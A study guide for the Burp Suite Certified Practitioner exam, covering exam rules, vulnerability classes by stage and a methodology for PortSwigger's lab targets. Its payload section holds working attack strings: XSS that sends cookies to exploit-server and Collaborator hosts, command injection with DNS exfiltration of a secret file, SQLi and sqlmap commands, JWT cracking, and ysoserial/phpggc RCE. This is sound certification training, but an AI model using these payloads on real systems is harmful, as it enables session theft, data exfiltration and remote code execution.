# BSCP — Exam & Practice Exam Guide

> **Honest disclaimer — read this first.**
> The BSCP **practice exam and the real exam pull random vulnerabilities from a pool** — they are *not* fixed labs with published, 1-to-1 solutions, and PortSwigger deliberately does not release exam walkthroughs. So this file is **NOT "the solution to practice exam 1 and 2"** (that doesn't exist). It is:
> - The official exam structure & rules (from portswigger.net).
> - The vulnerability **pool per stage** and a **methodology / thought-flow** compiled from PortSwigger's own hints + public community field guides.
> Use it to drill the *process*, not to memorize answers. When you hit the real exam you'll get a different combination — the win condition is having a repeatable method, especially for encoding/obfuscation.

---

## 1. Exam structure (official)

**Real exam:** 4 hours · **2 applications** · each app = **3 stages**, completed **in order**:

- **Stage 1 — Access any user account** (get an authenticated session, e.g. as `carlos`).
- **Stage 2 — Reach the admin interface at `/admin`** (privilege escalation or compromise the administrator).
- **Stage 3 — Read `/home/carlos/secret`** from the filesystem via the admin interface, and submit it with "submit solution".

**Practice exam:** 2 hours · **1 application** · same 3-stage model. (This is what you've been doing.)

**Official rules that matter:**
- Stages must be done **in order** — don't attack `/admin` before you have a user; don't try to read files before you have admin.
- Outbound traffic from the vulnerable servers is **restricted**: you can only reach the **public Burp Collaborator** server and the **integrated exploit server**.
- **No guessing** of folders/filenames/parameter names — nothing is hidden by obscurity.
- **Exploitation, not just detection**, is required. An XSS `alert()` isn't enough — you must steal a session. For SQLi you must extract real creds and log in.
- The victim bot runs **Chromium** — pick XSS vectors that work in Chrome. It visits the homepage (~every 15s per community notes) and clicks links in emails.
- Official line: *"The exam also requires you to be able to adapt your attack methods to bypass broken defenses — specifically, obfuscating attacks using encodings."* → see `waf_bypass.md`.
- Recommended tools: **Burp Scanner (targeted scans)**, `ysoserial`, **HTTP Request Smuggler**. Use Burp Scanner on selected insertion points when stuck — a full scan won't fit in the time.

---

## 2. The vulnerability pool, by stage

Community field guides (n0xturne, DingyShark) agree closely on which classes tend to appear where. Treat this as a **checklist to run per stage**, not a guarantee.

### Stage 1 — Foothold (get a user session)
- **XSS** (reflected/stored/DOM) → steal the victim's session cookie (deliver via exploit server).
- **Authentication** flaws → brute-force, default creds, password-reset abuse.
- **HTTP Host header** → password-reset poisoning.
- **Web cache poisoning** → serve malicious JS to the victim.
- **HTTP request smuggling** → capture another user's request/session.

### Stage 2 — Privesc (become admin)
- **SQL injection** → extract the administrator's password/credentials.
- **JWT** → `alg:none`, weak secret, `jwk`/`kid` injection, RS256→HS256 confusion.
- **Access control / IDOR** → modifiable `roleid`/role field, `X-Original-URL: /admin`.
- **CSRF** → force an admin-triggered action.
- **OAuth** → `redirect_uri` abuse, missing `state`.
- **CORS** → steal admin data.
- **Prototype pollution** (client-side) → `isAdmin` style escalation.
- **Insecure deserialization** (type confusion) → flip an `admin` boolean.

### Stage 3 — Exfiltration (read `/home/carlos/secret`)
- **SSRF** → reach an internal file-read service (community note: often `http://localhost:6566/home/carlos/secret`).
- **Directory / path traversal** → read the file directly.
- **XXE** → read the file / OOB exfil.
- **OS command injection** → read/exfiltrate the secret.
- **SSTI** → RCE to read the file.
- **File upload** → web shell.
- **Deserialization gadget chains** (`ysoserial`, `phpggc`) → RCE.
- **Server-side prototype pollution** → RCE.

> Note: some labs want a file **deleted** (`/home/carlos/morale.txt`) rather than the secret **read** — always confirm the objective. In the exam, Stage 3 is always "read `/home/carlos/secret` and submit it."

---

## 3. Methodology / thought-flow (the part worth drilling)

### Recon (do this on every app, first)
1. Browse the whole app through Burp with a logged-in and logged-out session; build the site map.
2. Note: login, registration, password reset, search, comments, file upload, stock check, account/profile, any `/admin`.
3. Check for exposed version control: `wget -r https://LAB-ID.web-security-academy.net/.git/` then `git log` / `git show <hash>` for removed credentials.
4. Run **targeted** Burp scans on interesting insertion points (search, cookies, headers, JSON fields). Full scan = too slow.
5. Useful BApp extensions: **Param Miner**, **HTTP Request Smuggler**, **JWT Editor**, **Hackvertor**, **Java Deserialization Scanner**, **Server-Side Prototype Pollution Scanner**, ActiveScan++.

### Stage 1 flow
- Is there reflected/stored input that reaches the victim? → XSS → steal cookie (see payloads below).
- Password reset present? → test Host-header poisoning, token leakage via Referer, token reuse, attacker-controlled `username`.
- Login? → try `wiener:peter`; rotate `X-Forwarded-For: 127.0.0.{N}` to beat throttling; check a `stay-logged-in` cookie (`base64(user:md5(pass))` → crack).
- Odd proxy behavior/timeouts? → request smuggling.

### Stage 2 flow
- Inspect every token/cookie/JSON field you control. Is there a `role`, `roleid`, `isAdmin`, `admin`?
- JWT? → test `alg:none`, crack weak secret (`hashcat -m 16500`), `jwk`/`kid` injection, RS256→HS256.
- A SQLi anywhere? → dump admin creds (tables/cols are easy — "a couple of minutes", per official hint).
- `/admin` blocked? → `X-Original-URL: /admin`, `Host: localhost`, access-control gaps.
- CSRF/OAuth/CORS to act as / steal from admin.

### Stage 3 flow
- Admin panel usually exposes a "dangerous" feature: file download (SSRF/traversal), user import (XXE), email template (SSTI), image resize (command injection), file upload (web shell).
- Map the feature to the class, then exploit to read `/home/carlos/secret`.
- Remember outbound is restricted → exfiltrate via **Collaborator (DNS/HTTP)** or the **exploit server**. Blind reads often only give **DNS callbacks**:
  - `nslookup -q=cname $(cat /home/carlos/secret).BURP-COLLABORATOR-SUBDOMAIN` (DNS exfil pattern).

---

## 4. High-value payloads to have ready (exam-oriented)

**XSS cookie exfil (JS-string context):**
```
'-fetch('https://YOUR-EXPLOIT.exploit-server.net/?c='+document.cookie)-'
```
**Stored XSS cookie theft:**
```
<script>new Image().src="https://YOUR-COLLAB.oastify.com/steal?c="+document.cookie;</script>
```
**XSS that reads a CSRF token then changes email:** XHR `GET /my-account`, regex the `csrf` token, `POST /my-account/change-email`.

**SQLi quick probes:**
```
'  |  ' OR '1'='1  |  '||pg_sleep(5)--  |  ';WAITFOR DELAY '0:0:5'--  |  ' AND SLEEP(5)--
```
Login bypass: `administrator'--`. Then `sqlmap -u '<URL>' -p <param> --batch --level 5 --risk 3 --dbs` to pull the admin password fast.

**JWT:** flip `sub` to `administrator`; `hashcat -a 0 -m 16500 <jwt> rockyou.txt`; `kid` traversal `../../../../../dev/null` with key `k = AA==`.

**OS command injection (email field):**
```
Time:  email=x||ping+-c+10+127.0.0.1||
OOB:   email=x||nslookup+x.BURP-COLLABORATOR-SUBDOMAIN||
Exfil: nslookup -q=cname $(cat /home/carlos/secret).burp.oastify.com
```

**Deserialization RCE:**
```
java -jar ysoserial-all.jar CommonsCollections4 'rm /home/carlos/morale.txt' | base64 -w 0
phpggc Symfony/RCE4 exec 'rm /home/carlos/morale.txt' | base64 -w 0   (then sign with leaked secret)
```

**SSRF internal reach:** `http://localhost:6566/home/carlos/secret`, `http://127.1/admin/`, open-redirect chain via `path=`.

---

## 5. Practice-exam specific notes
- Only **1 app, 2 hours** — treat it as one half of the real exam. If you can clear all 3 stages inside ~90 min, you're on pace for the real thing.
- It is **re-runnable** and **randomized** — each run can give a different vuln combo, which is exactly why drilling the *method* (and encoding) beats memorizing.
- After clearing it, re-run and **force yourself to log which encoding/obfuscation each payload needed and why** — that's the gap you identified.

---

## 6. Problem-solving (official advice when a payload "should" work but doesn't)
- If attacking the victim, **test on your own browser first** and watch the HTTP sequence in Burp.
- If adapting an Academy lab, **analyze how this app differs** from the lab.
- Identify your assumptions and test each one.
- If a hypothesis shows no measurable signal after a few controlled tries, **mark it and move on** — don't tunnel.

---

## Sources
- [Exam hints and guidance — PortSwigger](https://portswigger.net/web-security/certification/exam-hints-and-guidance)
- [How it works — PortSwigger](https://portswigger.net/web-security/certification/how-it-works)
- [How to prepare — PortSwigger](https://portswigger.net/web-security/certification/how-to-prepare)
- [n0xturne/BSCP-Exam-Field-Guide](https://github.com/n0xturne/BSCP-Exam-Field-Guide)
- [DingyShark/BurpSuiteCertifiedPractitioner](https://github.com/DingyShark/BurpSuiteCertifiedPractitioner)
- [botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study](https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study)
- [Study & Exam Guide for the BSCP — Jacob Larsen (LinkedIn)](https://www.linkedin.com/pulse/study-exam-guide-burp-suite-certified-practitioner-bscp-jacob-larsen)
- [How To Pass the BSCP Exam in 2026 — Shawn (Medium)](https://medium.com/@shawn2600/how-to-pass-the-burp-suite-certified-practitioner-bscp-exam-in-2026-c7317b5d5775)
- [BSCP Guide 2025 — Karol Czubernat (Medium)](https://medium.com/@KarolCzubernat/bscp-guide-how-to-prepare-for-the-burp-suite-certified-practitioner-exam-2025-63a212cb671e)
